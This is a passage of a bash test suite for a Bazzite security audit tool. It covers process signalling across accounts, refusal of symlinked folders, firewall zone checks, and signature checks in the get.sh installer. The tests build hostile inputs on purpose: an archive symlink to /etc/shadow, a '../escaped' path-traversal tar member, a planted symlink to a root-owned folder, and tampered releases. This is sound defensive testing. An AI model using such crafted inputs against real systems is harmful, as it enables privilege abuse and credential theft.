      [[ $rc -eq 3 ]] && grep -q ' fix: end$' "$RUN_LOG" && grep -q 'end of the output (exit 3)' "$RUN_LOG" && echo "fix-out-memory-bounded" )
    rm -rf -- "$RUN_TMP"
    # What a program of another account wrote: no more lines of it than
    # _LOG_FOREIGN_LINES in one go.
    : > "$RUN_LOG"; _log_foreign "x: " "$(seq 1 $(( _LOG_FOREIGN_LINES + 100 )))"
    [[ "$(wc -l < "$RUN_LOG")" -eq $(( _LOG_FOREIGN_LINES + 1 )) && "$(tail -n 1 "$RUN_LOG")" == *" x: (more lines were dropped)" ]] \
        && grep -q " x: ${_LOG_FOREIGN_LINES}\$" "$RUN_LOG" && ! grep -q " x: $(( _LOG_FOREIGN_LINES + 1 ))\$" "$RUN_LOG" && echo "foreign-log-lines-capped"
) > "$W/undo-out.out" 2>&1
for m in undo-out-small-ok undo-out-status-kept undo-out-large-ok-is-ok undo-out-failure-logs-the-end undo-out-memory-bounded undo-out-nul-bytes-dropped undo-out-long-line-cut \
         fix-out-capped-marked-cleaned fix-out-memory-bounded foreign-log-lines-capped; do
    expect "$W/undo-out.out" "$m" "$m"
done

# The real front end, started the real way (as the desktop user, through
# runuser, in a session of its own). Until the first request it needs no
# Qt, so this runs here: it has no descriptor on the run log, it is ended by
# ui_front_stop, and it leaves by itself when the root side is killed while
# another child of the root side still holds the pipes (so there is no EOF).
install -d -m 755 -o "$U" "$UH/bsa-front" "$UH/bsa-front/ui"
install -m 644 "$HERE/../ui/app.py" "$UH/bsa-front/ui/app.py"
cat > "$W/owner.sh" <<'OWNEREOF'
# shellcheck disable=SC1090
source "$TOOL"
RUN_LOG="$W/owner-run.log"; : > "$RUN_LOG"; RUN_TMP=$(mktemp -d "$W/owner-rt.XXXXXX")
DESKTOP_USER="$U"; DESKTOP_UID=$(id -u "$U"); UI_MODE=kde; _QML_OK=yes; SCRIPT_DIR="$UH/bsa-front"
ui_front_start
sleep 300 &
echo "$!" > "$W/owner.sleep"
# Until the front end's own process (python, as the desktop user) is there.
for _ in $(seq 1 200); do
    _proc_tree "$_UI_FRONT_PID" "$_UI_FRONT_START" > "$W/owner.tree"
    while read -r p _ k; do
        [[ "$k" == user && "$(tr '\0' ' ' 2>/dev/null < "/proc/$p/cmdline")" == *"app.py serve"* ]] && break 2
    done < "$W/owner.tree"
    sleep 0.1
done
if [[ "${1:-}" == stop || "${1:-}" == stuck ]]; then
    if [[ "$1" == stuck ]]; then
        # The front end (python, the desktop user's) does not react any
        # more. Root's own signals are noted with the target's account.
        while read -r p _ k; do [[ "$k" == user ]] && kill -STOP "$p"; done < "$W/owner.tree"
        kill() { echo "${!#} $(stat -c %u "/proc/${!#}" 2>/dev/null)" >> "$W/owner.kills"; builtin kill "$@"; }
    fi
    : > "$W/owner.kills"; t0=$SECONDS
    ui_front_stop
    echo $(( SECONDS - t0 )) > "$W/owner.secs"
    unset -f kill
    mapfile -t tree < "$W/owner.tree"
    _procs_left "${tree[@]}" > "$W/owner.left"
    kill "$(cat "$W/owner.sleep")"
    exit 0
fi
: > "$W/owner.ready"
while :; do sleep 1; done
OWNEREOF
(
    # shellcheck disable=SC1090
    source "$TOOL"
    # front_pid — the process in owner.tree that is app.py and runs as $U.
    front_pid() {
        local p _
        while read -r p _; do
            [[ "$(tr '\0' ' ' 2>/dev/null < "/proc/$p/cmdline")" == *"app.py serve"* && "$(stat -c %U "/proc/$p" 2>/dev/null)" == "$U" ]] && echo "$p"
        done < "$W/owner.tree"
        return 0
    }
    env TOOL="$TOOL" W="$W" U="$U" UH="$UH" bash "$W/owner.sh" stop
    [[ "$(wc -l < "$W/owner.tree")" -ge 4 && ! -s "$W/owner.left" ]] && echo "real-front-stopped"

    # A front end that is stuck is ended within a few seconds: its own
    # processes (the desktop user's) by a signal sent as the desktop user,
    # never by root, which signals only root's helper processes.
    env TOOL="$TOOL" W="$W" U="$U" UH="$UH" bash "$W/owner.sh" stuck
    uid=$(id -u "$U")
    grep -q " user$" "$W/owner.tree" && grep -q " own$" "$W/owner.tree" && [[ ! -s "$W/owner.left" && "$(cat "$W/owner.secs")" -le 6 ]] \
        && echo "real-front-stuck-ended"
    [[ -s "$W/owner.kills" ]] && ! grep -qvE ' 0?$' "$W/owner.kills" && echo "real-front-root-signals-only-root-processes"
    # The signal sent as the desktop user: it ends that user's process, it
    # cannot end root's (the kernel refuses), and it checks the start time.
    DESKTOP_USER="$U"; DESKTOP_UID=$uid
    runuser -u "$U" -- sleep 300 & ru=$!
    sleep 300 & rootp=$!
    up=""; for _ in $(seq 1 30); do up=$(pgrep -u "$U" -P "$ru" -x sleep) && break; sleep 0.1; done
    if [[ -n "$up" ]] && _proc_stat "$up"; then
        ustart=$_PS_START; _proc_stat "$rootp"; rstart=$_PS_START
        # Root's own signal is for root's own processes: not for one of
        # another account, even with the right id and start time.
        _kill_same KILL "$up" "$ustart"; ksrc=$?
        _kill_same 0 "$rootp" "$rstart" && [[ $ksrc -ne 0 ]] && echo "root-signal-not-for-another-account"
        _ui_front_signal KILL "$up 1$ustart user" "$rootp $rstart user"; sleep 0.3
        [[ -d "/proc/$up" && -d "/proc/$rootp" ]] && echo "user-signal-spares-root-and-reused-ids"
        _ui_front_signal KILL "$up $ustart user"
        for _ in $(seq 1 30); do [[ -d "/proc/$up" ]] || break; sleep 0.1; done
        [[ ! -d "/proc/$up" ]] && echo "user-signal-ends-the-users-process"
    fi
    kill "$rootp" "$ru" 2>/dev/null

    # Whose a process is. One of root's below the desktop user's front
    # end is nobody's here ("other": root did not start it), and so is one
    # whose real and effective accounts differ (a setuid program). Neither
    # is signalled, by root or as the desktop user.
    cat > "$W/lineage.py" <<'LINEAGEEOF'
import os, pwd, subprocess, sys, time
uid = int(sys.argv[1])
if sys.argv[2] == "below":
    # A program of root's, started before this process becomes the user's.
    child = subprocess.Popen(["sleep", "300"]).pid
    os.setgroups([]); os.setgid(pwd.getpwuid(uid).pw_gid); os.setuid(uid)
else:
    child = 0
    os.setresuid(uid, 0, 0)
print("ready", child, flush=True)
time.sleep(300)
LINEAGEEOF
    ( python3 -I "$W/lineage.py" "$uid" below > "$W/lineage-below.out"; : ) & top=$!
    python3 -I "$W/lineage.py" "$uid" split > "$W/lineage-split.out" & split=$!
    for _ in $(seq 1 100); do grep -q ready "$W/lineage-below.out" && grep -q ready "$W/lineage-split.out" && break; sleep 0.1; done
    below=$(awk '{ print $2 }' "$W/lineage-below.out")
    _proc_stat "$top"; mapfile -t lt < <(_proc_tree "$top" "$_PS_START")
    if [[ ${#lt[@]} -eq 3 && "${lt[0]}" == "$top "*" own" && "${lt[1]}" == *" user" && "${lt[2]}" == "$below "*" other" ]]; then
        _ui_front_signal KILL "${lt[@]}"
        for _ in $(seq 1 50); do _proc_stat "$top" || break; sleep 0.1; done
        ! _proc_stat "$top" && ! _proc_stat "${lt[1]%% *}" && _proc_stat "$below" && echo "root-process-below-the-user-is-left-alone"
    fi
    _proc_stat "$split"; sstart=$_PS_START
    [[ "$(_proc_tree "$split" "$sstart")" == "$split $sstart other" ]] && ! _proc_uid "$split" && ! _kill_same KILL "$split" "$sstart" \
        && { _ui_front_signal KILL "$split $sstart other"; sleep 0.3; _proc_stat "$split"; } && echo "setuid-process-is-left-alone"
    kill -KILL "$top" "$below" "$split" 2>/dev/null

    rm -f "$W/owner.ready"
    env TOOL="$TOOL" W="$W" U="$U" UH="$UH" bash "$W/owner.sh" & owner=$!
    for _ in $(seq 1 50); do [[ -e "$W/owner.ready" ]] && break; sleep 0.1; done
    py=$(front_pid)
    if [[ -n "$py" && -d "/proc/$py" ]]; then
        echo "real-front-runs-as-user"
        # Read as that user: root in a container may not look at them.
        # shellcheck disable=SC2016
        fds=$(runuser -u "$U" -- sh -c 'for f in "/proc/$1/fd"/*; do printf "%s=%s\n" "${f##*/}" "$(readlink "$f")"; done' sh "$py" 2>/dev/null)
        [[ "$fds" == *$'\n'* && "$fds" != *owner-run.log* && "$fds" == *"2=pipe:"* ]] && echo "real-front-no-log-descriptor"
        kill -9 "$owner"; wait "$owner" 2>/dev/null
        kill -0 "$(cat "$W/owner.sleep")" 2>/dev/null && echo "pipes-still-held"
        for _ in $(seq 1 80); do [[ -d "/proc/$py" ]] || break; sleep 0.1; done
        [[ ! -d "/proc/$py" ]] && echo "real-front-leaves-when-root-side-is-killed"
    fi
    kill "$(cat "$W/owner.sleep")" 2>/dev/null
    mapfile -t tree < "$W/owner.tree"; _ui_front_reap "${tree[@]}"
) > "$W/owner.out" 2>&1
for m in real-front-stopped real-front-stuck-ended real-front-root-signals-only-root-processes root-signal-not-for-another-account user-signal-spares-root-and-reused-ids \
         root-process-below-the-user-is-left-alone setuid-process-is-left-alone \
         user-signal-ends-the-users-process real-front-runs-as-user real-front-no-log-descriptor pipes-still-held real-front-leaves-when-root-side-is-killed; do
    expect "$W/owner.out" "$m" "$m"
done

# The front end itself: every page the root side can ask for has its file
miss=""
for f in $(python3 -I -c 'import ast, sys
for node in ast.walk(ast.parse(open(sys.argv[1]).read())):
    if isinstance(node, ast.Assign) and getattr(node.targets[0], "id", "") == "PAGES":
        print(" ".join(ast.literal_eval(node.value).values()))' "$HERE/../ui/app.py") Shell.qml Progress.qml; do
    [[ -f "$HERE/../ui/qml/$f" ]] || miss+=" $f"
done
if [[ -z "$miss" ]] && grep -q '"serve"' "$HERE/../ui/app.py"; then ok "every page file of the front end is there"; else bad "front end: missing page files:${miss:- (or no serve mode)}"; fi

# Reports go into the user's folder as the user: a symlink there to a
# root-owned folder must not make root create files in it.
mkdir -p "$W/rootdir"; chmod 755 "$W/rootdir"
runuser -u "$U" -- ln -sfn "$W/rootdir" "$UH/evil-reports"
sleep 1
"$TOOL" --no-gui --no-wizard --report-only --use gaming --check selinux --report-dir "$UH/evil-reports" \
    < /dev/null > "$W/run6a.out" 2>&1
[[ -z "$(ls -A "$W/rootdir")" ]] && ok "no report written through a user's symlink" || bad "report written into $W/rootdir"
expect "$W/run6a.out" "Could not write to" "falls back to the state folder"

# Undo steps run as root, so a state folder root does not own is refused.
mkdir -p "$W/userstate"; chown "$U" "$W/userstate"
AUDIT_STATE_DIR="$W/userstate" "$TOOL" --no-gui --no-wizard --report-only --use gaming --check selinux \
    < /dev/null > "$W/run6h.out" 2>&1
rc=$?
[[ $rc -ne 0 ]] && grep -q "not a folder owned by root" "$W/run6h.out" && [[ -z "$(ls -A "$W/userstate")" ]] \
    && ok "a state folder root does not own is refused" || bad "user-owned state folder used (exit $rc)"
ln -sfn "$STATE" "$W/statelink"
AUDIT_STATE_DIR="$W/statelink/" "$TOOL" --no-gui --no-wizard --report-only --use gaming --check selinux \
    < /dev/null > "$W/run6i.out" 2>&1
rc=$?
[[ $rc -ne 0 ]] && grep -q "not a folder owned by root" "$W/run6i.out" \
    && ok "a state folder reached through a symlink (trailing slash) is refused" || bad "symlinked state folder used (exit $rc)"

sleep 1
"$TOOL" --no-gui --no-wizard --report-only --use gaming --check deep_etc_changes --report-dir "$UH/Documents/r6" \
    < /dev/null > "$W/run6b.out" 2>&1
expect "$W/run6b.out" "Running 1 checks" "a deep check named with --check runs without --deep"
expect "$W/run6b.out" "standard check + named deep checks" "the depth label says so"

# Only numbers changed (image age, update count): nothing is "new".
sleep 1
sed -i "s/\"timestamp\": [0-9]*/\"timestamp\": $((NOW - 41 * 86400))/" "$W/status.json"
printf 'org.mozilla.firefox\norg.freedesktop.Platform\norg.kde.Platform\n' > "$W/fp-updates"
"$TOOL" --no-gui --no-wizard --report-only --use gaming --check system_updates,flatpak --report-dir "$UH/Documents/r6" \
    < /dev/null > "$W/run6c.out" 2>&1
MD6=$(ls -t "$UH"/Documents/r6/*.md | head -n1)
expect "$MD6" "3 Flatpak update(s) waiting" "update count changed"
expect "$MD6" "The system image is 41 days old" "image age changed"
expect "$MD6" "- No changes." "changed numbers are not new findings"
reject "$W/run6c.out" "since last check" "summary shows no new or resolved findings"

# The default zone is judged even when no connection uses it right now:
# enp5s0 is bound to the tight zone home, FedoraWorkstation stays the
# default (the stand-in firewalld's state says so).
sleep 1
python3 -I -c '
import json, sys
st = json.load(open(sys.argv[1]))
st["active_zones"] = {"home": {"interfaces": ["enp5s0"], "sources": []}}
st["zones"]["FedoraWorkstation"]["interfaces"] = []
st["zones"]["home"] = {"target": "default", "interfaces": ["enp5s0"], "services": ["dhcpv6-client", "mdns"], "ports": []}
json.dump(st, open(sys.argv[2], "w"))' "$W/fw-state0.json" "$W/fw-state.json"
: > "$W/calls.log"; : > "$W/busctl.log"
"$TOOL" --no-gui --no-wizard --report-only --use gaming --check firewall --report-dir "$UH/Documents/r6" \
    < /dev/null > "$W/run6d.out" 2>&1
MD6=$(ls -t "$UH"/Documents/r6/*.md | head -n1)
expect "$MD6" "the default zone 'FedoraWorkstation', which new connections get" "unused default zone checked"
expect "$MD6" "### [LOW] The firewall lets in far more" "lower severity while no connection uses it"
# Each zone's settings are read once in the run (lib/fwreach.py asks
# firewalld over D-Bus; the check keeps its answer), and nothing parses
# firewall-cmd --list-all.
for z in home FedoraWorkstation; do
    n=$(grep -c -- " getZoneSettings2 s ${z}\$" "$W/busctl.log" || true)
    [[ "$n" -eq 1 ]] && ok "zone ${z} read once" || bad "zone ${z} read ${n} times"
done
reject "$W/calls.log" "--list-all" "zones not read from firewall-cmd text"
cp "$W/fw-state0.json" "$W/fw-state.json"

# Undoing an older run while a newer one has changes asks first.
mkdir -p "$STATE/undo/29991231-235959"
printf '#!/usr/bin/env bash\n# TITLE: newer change\n# Applied: now\nset -uo pipefail\ntrue\n' \
    > "$STATE/undo/29991231-235959/01-undo.sh"
sleep 1
printf '2\nn\n' | timeout 180 script -qec "'$TOOL' --no-gui --undo" /dev/null > "$W/run6e.out" 2>&1
expect "$W/run6e.out" "newer run(s) also made changes" "undoing an older run warns"
[[ -f "$UNDO4/02-undo.sh" ]] && ok "cancelled undo changed nothing" || bad "older run undone after cancel"
rm -rf "$STATE/undo/29991231-235959"

# --no-dashboard goes straight to the fix list and then finishes.
sleep 1
cp "$FX/etc/sudoers.d/bdatest" "$W/sudoers.before6"
printf '\nn\n' | timeout 180 script -qec "'$TOOL' --no-gui --no-wizard --no-dashboard --fix --use gaming --check sudo --report-dir '$UH/Documents/r6'" /dev/null \
    > "$W/run6g.out" 2>&1
rc=$?
[[ $rc -eq 0 ]] && ok "--no-dashboard run finished" || bad "--no-dashboard run exit $rc"
expect "$W/run6g.out" "Choose what to fix" "--no-dashboard shows the fix list"
reject "$W/run6g.out" "Pick a check" "--no-dashboard skips the dashboard"
cmp -s "$W/sudoers.before6" "$FX/etc/sudoers.d/bdatest" && ok "declined fix changed nothing" || bad "sudoers changed after decline"

# "stable-42" pins Fedora 42 on the stable channel.
sleep 1
sed -i 's#bazzite:stable"#bazzite:stable-42"#' "$W/status.json"
"$TOOL" --no-gui --no-wizard --report-only --use gaming --check system_updates --report-dir "$UH/Documents/r6" \
    < /dev/null > "$W/run6f.out" 2>&1
MD6=$(ls -t "$UH"/Documents/r6/*.md | head -n1)
expect "$MD6" "The system is pinned to Fedora 42" "stable-42 is a Fedora pin"
expect "$MD6" "When you are ready: rpm-ostree rebase ostree-unverified-registry:ghcr.io/ublue-os/bazzite:stable" "... back to its channel"

# --check/--skip without a list must not quietly mean "every check".
for flag in --check --skip; do
    "$TOOL" --list-checks "$flag" < /dev/null > "$W/run7a.out" 2>&1
    rc=$?
    [[ $rc -ne 0 ]] && grep -q "needs a list of checks" "$W/run7a.out" \
        && ok "${flag} without a list is refused" || bad "${flag} without a list accepted (exit $rc)"
done
"$TOOL" --list-checks --check nosuch < /dev/null > "$W/run7b.out" 2>&1
expect "$W/run7b.out" "Unknown check for --check: nosuch " "an unknown check is named as typed"

# Not a Fedora Atomic system and nobody to ask: say so, don't exit quietly.
mkdir -p "$W/plainroot/etc"
printf 'NAME="Other"\nID=other\nPRETTY_NAME="Other Linux"\n' > "$W/plainroot/etc/os-release"
AUDIT_ROOT="$W/plainroot" "$TOOL" --no-gui --no-wizard --report-only --use gaming --check selinux \
    < /dev/null > "$W/run7c.out" 2>&1
rc=$?
[[ $rc -ne 0 ]] && grep -q "nothing was checked" "$W/run7c.out" \
    && ok "non-interactive run on another system says why it stops" || bad "non-Atomic system: exit $rc, no reason given"

# One published version: --version, SCRIPT_VERSION and the changelog section.
ver=$(sed -n 's/^readonly SCRIPT_VERSION="\(.*\)"/\1/p' "$TOOL")
got=$("$TOOL" --version 2>/dev/null || true)
if [[ "$got" == "bazzite-sec-audit $ver" && "$ver" =~ ^[0-9]+(\.[0-9]+){1,3}$ ]] \
    && grep -q "^## \[${ver}\]" "$HERE/../CHANGELOG.md"; then
    ok "version string is ${ver}"
else
    bad "version string: declared '${ver:-}', --version '${got:-}', changelog section missing"
fi

# The README's pictures show what the tool itself makes for those pages.
if bash "$HERE/ui/readme-samples.sh" > "$W/readme-samples.json" \
    && python3 -I -c 'import json, sys
made, s = json.load(open(sys.argv[1])), json.load(open(sys.argv[2]))
def diff(a, b, at):
    if isinstance(a, dict) and isinstance(b, dict):
        return [d for k in sorted(set(a) | set(b)) for d in diff(a.get(k), b.get(k), at + "." + k)]
    if isinstance(a, list) and isinstance(b, list) and len(a) == len(b):
        return [d for i, (x, y) in enumerate(zip(a, b)) for d in diff(x, y, "%s[%d]" % (at, i))]
    return [] if a == b else ["%s: made %r, sample %r" % (at, a, b)]
out = [d for k, v in made.items() for d in diff(v, s.get(k), k)]
for d in out[:10]:
    print("    " + d[:300])
sys.exit(len(made) != 3 or bool(out))' \
        "$W/readme-samples.json" "$HERE/ui/samples.json"; then
    ok "the README's samples are what the tool makes"
else
    bad "tests/ui/samples.json *-readme differ from what tests/ui/readme-samples.sh makes: make them again (docs/ui.md)"
fi
# ... and the pictures were made from those samples.
want=$(python3 -I -c 'import hashlib, json, sys
s = json.load(open(sys.argv[1]))
print(hashlib.sha256(json.dumps([s[k] for k in ("wizard-readme", "dashboard-readme", "confirm-readme")],
                                sort_keys=True, ensure_ascii=False).encode("utf-8")).hexdigest())' "$HERE/ui/samples.json")
if [[ -n "$want" && "$(cat "$HERE/../docs/screenshots/samples.sha256" 2>/dev/null)" == "$want" ]]; then
    ok "the README's pictures show the current samples"
else
    bad "docs/screenshots/samples.sha256 does not match the README samples: make the pictures again (docs/ui.md)"
fi

# ---------------------------------------------------------------- get.sh
# The one-command download (README "Use it"): its release key is the one in
# release-signers; it installs a release only with a good signature by that
# key and a matching checksum, unpacks only the tool's own folder, replaces
# only a copy it placed, and refuses root. curl is a stub that serves a
# release made here and signed with a throwaway key.
echo "get.sh"
GET="$HERE/../get.sh"
if sed -n "/<< 'KEYS'\$/,/^KEYS\$/p" "$GET" | sed '1d;$d' | cmp -s - "$HERE/../release-signers"; then
    ok "get.sh carries the key in release-signers"
else
    bad "get.sh's release key (between << 'KEYS' and KEYS) differs from release-signers"
fi
out=$(bash -s -- --help < "$GET" 2>&1) && [[ "$out" == "get.sh [--install"* && "$out" != *unbound* ]] \
    && ok "get.sh --help works piped into bash (set -u, no BASH_SOURCE)" || bad "get.sh --help piped: $out"
# Under pipefail "cmd | grep -q" fails at random (grep ends at the first
# match, cmd then by SIGPIPE): the tool reads with "grep -q ... < <(cmd)".
# Lines continued with "\" or after a "|" are joined first, so a pipe that
# goes on in the next line is seen too ("||" is no pipe).
_gq_scan() {
    local f
    for f in "$@"; do
        awk -v F="$f" '{ l = l $0 }
            /\\[[:space:]]*$/ { sub(/\\[[:space:]]*$/, "", l); next }
            /(^|[^|])\|[[:space:]]*$/ { next }
            { print F ":" NR ": " l; l = "" }' "$f"
    done | grep -E '(^|[^|])\|[[:space:]]*(e|f)?grep[^|;&]*[[:space:]]-(-quiet|-silent|[a-zA-Z0-9]*q)'
}
printf 'a | grep -q x\nb |\\\n    grep -q y\nc |\n  grep -qx z\nd ||\n  grep -q w\ne || grep -q v\nf | \\\n  sort | \\\n  grep -c u\n' > "$W/gq-sample.sh"
gq=$(_gq_scan "$W/gq-sample.sh")
[[ "$(wc -l <<< "$gq")" == 3 && "$gq" == *" a | grep -q x"* && "$gq" == *"b |    grep -q y"* && "$gq" == *"c |  grep -qx z"* ]] \
    && ok "no-grep-q-pipes-sees-continued-lines" || bad "no-grep-q-pipes-sees-continued-lines: $gq"
mapfile -t GQF < <(find "$HERE/../lib" "$HERE/../checks" "$HERE/../ui" -type f -name '*.sh'; printf '%s\n' "$TOOL" "$HERE/../get.sh")
gq=$(_gq_scan "${GQF[@]}")
[[ -z "$gq" ]] && ok "no-grep-q-pipes" || bad "no-grep-q-pipes: $gq"
if command -v ssh-keygen > /dev/null; then
    G="$W/get"; mkdir -p "$G/k" "$G/bin" "$G/pkg/bazzite-sec-audit-9.9.9/lib" "$G/pkg/bazzite-sec-audit-9.9.9/checks" "$G/pkg/bazzite-sec-audit-9.9.9/ui" "$G/rel/v9.9.9" "$G/home"
    ssh-keygen -q -t ed25519 -N '' -f "$G/k/key"; ssh-keygen -q -t ed25519 -N '' -f "$G/k/other"
    printf 'release@bazzite-sec-audit namespaces="bazzite-sec-audit-release" %s\n' "$(cut -d' ' -f1-2 "$G/k/key.pub")" > "$G/k/signers"
    # get.sh with the throwaway key in place of the release key.
    awk -v s="$G/k/signers" "/<< 'KEYS'\$/ { print; while ((getline l < s) > 0) print l; skip = 1; next }
         /^KEYS\$/ { skip = 0 } !skip" "$GET" > "$G/get.sh"
    cp "$G/k/signers" "$G/pkg/bazzite-sec-audit-9.9.9/release-signers"
    printf '#!/bin/bash\necho "TOOL-RAN in $PWD with: $*"\n' > "$G/pkg/bazzite-sec-audit-9.9.9/bazzite-sec-audit.sh"
    chmod 755 "$G/pkg/bazzite-sec-audit-9.9.9/bazzite-sec-audit.sh"
    getrel() {  # getrel [KEY] — sign the package in $G/pkg as release 9.9.9
        tar -C "$G/pkg" -czf "$G/rel/v9.9.9/bazzite-sec-audit-9.9.9.tar.gz" bazzite-sec-audit-9.9.9
        signrel "${1:-}"
    }
    signrel() {  # signrel [KEY] — sign the archive in $G/rel/v9.9.9 as it is
        (cd "$G/rel/v9.9.9" && sha256sum bazzite-sec-audit-9.9.9.tar.gz > SHA256SUMS && rm -f SHA256SUMS.sig)
        ssh-keygen -q -Y sign -f "${1:-$G/k/key}" -n bazzite-sec-audit-release "$G/rel/v9.9.9/SHA256SUMS"
        chmod -R a+rX "$G/rel"
    }
    # curl: the release files from $G/rel; the API names v9.9.9. Every call
    # is logged so the https-only options can be checked.
    cat > "$G/bin/curl" << EOF
#!/bin/bash
echo "curl \$*" >> "$G/curl.log"
out=""; url=""
while ((\$#)); do case "\$1" in -o) out="\$2"; shift 2 ;; -w|-H|--proto|--proto-redir|--connect-timeout|--max-time|--max-filesize) shift 2 ;; https://*) url="\$1"; shift ;; *) shift ;; esac; done
case "\$url" in
    https://api.github.com/repos/secopsxsaiyan/Bazzite_security_check/releases/latest) echo '{"tag_name": "v9.9.9"}' ;;
    https://github.com/secopsxsaiyan/Bazzite_security_check/releases/download/*)
        f="$G/rel/\${url#https://github.com/secopsxsaiyan/Bazzite_security_check/releases/download/}"
        [[ -f "\$f" ]] || exit 22; cp "\$f" "\$out" ;;
    *) exit 22 ;;
esac
EOF
    chmod 755 "$G/bin/curl"; chown -R "$U" "$G/home"; chmod -R a+rX "$G/bin" "$G/rel" "$G/get.sh"; chmod a+x "$G"; touch "$G/curl.log"; chmod 666 "$G/curl.log"
    rget() { runuser -u "$U" -- env HOME="$G/home" PATH="$G/bin:$PATH" bash "$G/get.sh" "$@" < /dev/null > "$G/out.txt" 2>&1; }
    D="$G/home/bazzite-sec-audit"
    getrel
    if rget --download-only && [[ -f "$D/bazzite-sec-audit.sh" && "$(cat "$D/.got-by-get-sh")" == 9.9.9 ]] \
       && grep -q 'Good "bazzite-sec-audit-release" signature for release@bazzite-sec-audit' "$G/out.txt" \
       && ! grep -q TOOL-RAN "$G/out.txt" && [[ "$(stat -c %U "$D")" == "$U" ]]; then
        ok "get.sh finds the latest release, verifies it and places it"
    else
        bad "get.sh --download-only: $(tr '\n' ' ' < "$G/out.txt")"
    fi
    if [[ "$(grep -c . "$G/curl.log")" -ge 4 ]] && ! grep -q -v -e "--proto =https --proto-redir =https --tlsv1.2" "$G/curl.log"; then
        ok "get.sh downloads over https only"
    else
        bad "get.sh: a curl call without the https-only options: $(cat "$G/curl.log")"
    fi
    rget --install --version 9.9.9 && grep -qx "TOOL-RAN in $D with: --install" "$G/out.txt" \
        && ok "get.sh --install replaces its own copy and starts the tool with --install" \
        || bad "get.sh --install: $(tr '\n' ' ' < "$G/out.txt")"
    rget && grep -qx "TOOL-RAN in $D with: " "$G/out.txt" \
        && ok "get.sh with no options starts a check-up" || bad "get.sh (no options): $(tr '\n' ' ' < "$G/out.txt")"
    # Refused: wrong key, wrong namespace, tampered archive, a link in the
    # archive, an unknown folder in the way, root. The copy in place stays.
    echo old > "$D/.got-by-get-sh"
    getrel "$G/k/other"
    ! rget --download-only && grep -q "signature of release 9.9.9 is not good" "$G/out.txt" && g1=1
    getrel; rm -f "$G/rel/v9.9.9/SHA256SUMS.sig"; ssh-keygen -q -Y sign -f "$G/k/key" -n file "$G/rel/v9.9.9/SHA256SUMS"
    ! rget --download-only && grep -q "signature of release 9.9.9 is not good" "$G/out.txt" && g2=1
    getrel; printf 'x' >> "$G/rel/v9.9.9/bazzite-sec-audit-9.9.9.tar.gz"
    ! rget --download-only && grep -q "does not match its checksum" "$G/out.txt" && g3=1
    ln -s /etc/shadow "$G/pkg/bazzite-sec-audit-9.9.9/shadow"; getrel; rm -f "$G/pkg/bazzite-sec-audit-9.9.9/shadow"
    ! rget --download-only && grep -q "does not look right" "$G/out.txt" && g4=1
    [[ "$(cat "$D/.got-by-get-sh")" == old ]] && g5=1
    if [[ ${g1:-0}${g2:-0}${g3:-0}${g4:-0}${g5:-0} == 11111 ]]; then
        ok "get.sh refuses a bad signature, checksum or archive and changes nothing"
    else
        bad "get.sh tamper checks: ${g1:-0}${g2:-0}${g3:-0}${g4:-0}${g5:-0} (want 11111)"
    fi
    getrel
    rm -rf "$D"; mkdir "$D"; echo mine > "$D/notes"; chown -R "$U" "$D"
    ! rget --download-only && grep -q "is not a copy made by this script" "$G/out.txt" && [[ "$(cat "$D/notes")" == mine ]] && g6=1
    rm -rf "$D"; mkdir -p "$D/.git"; touch "$D/bazzite-sec-audit.sh" "$D/release-signers" "$D/my-change"; chown -R "$U" "$D"
    rget --download-only && [[ -f "$D.git-clone/my-change" && -f "$D/.got-by-get-sh" ]] && grep -q "moved to $D.git-clone" "$G/out.txt" && g7=1
    ! env HOME="$G/home" PATH="$G/bin:$PATH" bash "$G/get.sh" --download-only > "$G/out.txt" 2>&1 \
        && grep -q "not as root" "$G/out.txt" && g8=1
    if [[ ${g6:-0}${g7:-0}${g8:-0} == 111 ]]; then
        ok "get.sh keeps a folder it did not place, moves a git clone aside, refuses root"
    else
        bad "get.sh folder/root checks: ${g6:-0}${g7:-0}${g8:-0} (want 111)"
    fi
    # An archive with a ".." member is refused, though signed; nothing is changed.
    rm -rf "$D" "$D.git-clone"; getrel; rget --download-only; echo old > "$D/.got-by-get-sh"
    python3 -I - "$G/rel/v9.9.9/bazzite-sec-audit-9.9.9.tar.gz" "$G/pkg" << 'PY'
import io, sys, tarfile
with tarfile.open(sys.argv[1], "w:gz") as t:
    t.add(sys.argv[2] + "/bazzite-sec-audit-9.9.9", arcname="bazzite-sec-audit-9.9.9")
    data = b"x\n"; m = tarfile.TarInfo("bazzite-sec-audit-9.9.9/../escaped"); m.size = len(data)
    t.addfile(m, io.BytesIO(data))
PY
    signrel
    ! rget --download-only && grep -q "does not look right" "$G/out.txt" && [[ ! -e "$G/home/escaped" && "$(cat "$D/.got-by-get-sh")" == old ]] && g9=1
    # The new copy cannot be renamed into place (mv fails): the previous copy is put back, and no temporary folder is left.
    getrel
    printf '#!/bin/bash\nfor a in "$@"; do [[ "$a" == */src/bazzite-sec-audit-9.9.9 ]] && exit 1; done\nexec /usr/bin/mv "$@"\n' > "$G/bin/mv"; chmod 755 "$G/bin/mv"
    ! rget --download-only && grep -q "The previous copy is back in place" "$G/out.txt" && [[ "$(cat "$D/.got-by-get-sh")" == old ]] \
        && [[ -z "$(find "$G/home" -maxdepth 1 -name '.bazzite-sec-audit-get.*')" ]] && g10=1
    rm -f "$G/bin/mv"
    rget --download-only && [[ "$(cat "$D/.got-by-get-sh")" == 9.9.9 && -z "$(find "$G/home" -maxdepth 1 -name '.bazzite-sec-audit-get.*')" ]] && g11=1
    if [[ ${g9:-0}${g10:-0}${g11:-0} == 111 ]]; then
        ok "get.sh refuses a \"..\" member, and a failed replace keeps the previous copy"
    else
        bad "get.sh replace checks: ${g9:-0}${g10:-0}${g11:-0} (want 111): $(tr '\n' ' ' < "$G/out.txt")"
    fi
    # "Latest" (unsigned, from GitHub) older than the copy in place is
    # refused, saying how to force it; --version takes it; a newer copy is
    # not needed for the same or a newer "latest".
    printf 'readonly SCRIPT_VERSION="10.0.0"\n' >> "$D/bazzite-sec-audit.sh"; echo old > "$D/.got-by-get-sh"
    ! rget --download-only && grep -q "older than the 10.0.0 in $D" "$G/out.txt" && grep -q -- "--version 9.9.9" "$G/out.txt" \
        && [[ "$(cat "$D/.got-by-get-sh")" == old ]] && g12=1
    rget --download-only --version 9.9.9 && [[ "$(cat "$D/.got-by-get-sh")" == 9.9.9 ]] && g13=1
    printf 'readonly SCRIPT_VERSION="9.9.9"\n' >> "$D/bazzite-sec-audit.sh"
    rget --download-only && [[ "$(cat "$D/.got-by-get-sh")" == 9.9.9 ]] && g14=1
    if [[ ${g12:-0}${g13:-0}${g14:-0} == 111 ]]; then
        ok "get.sh refuses a latest release older than the copy in place, unless asked for by --version"
    else
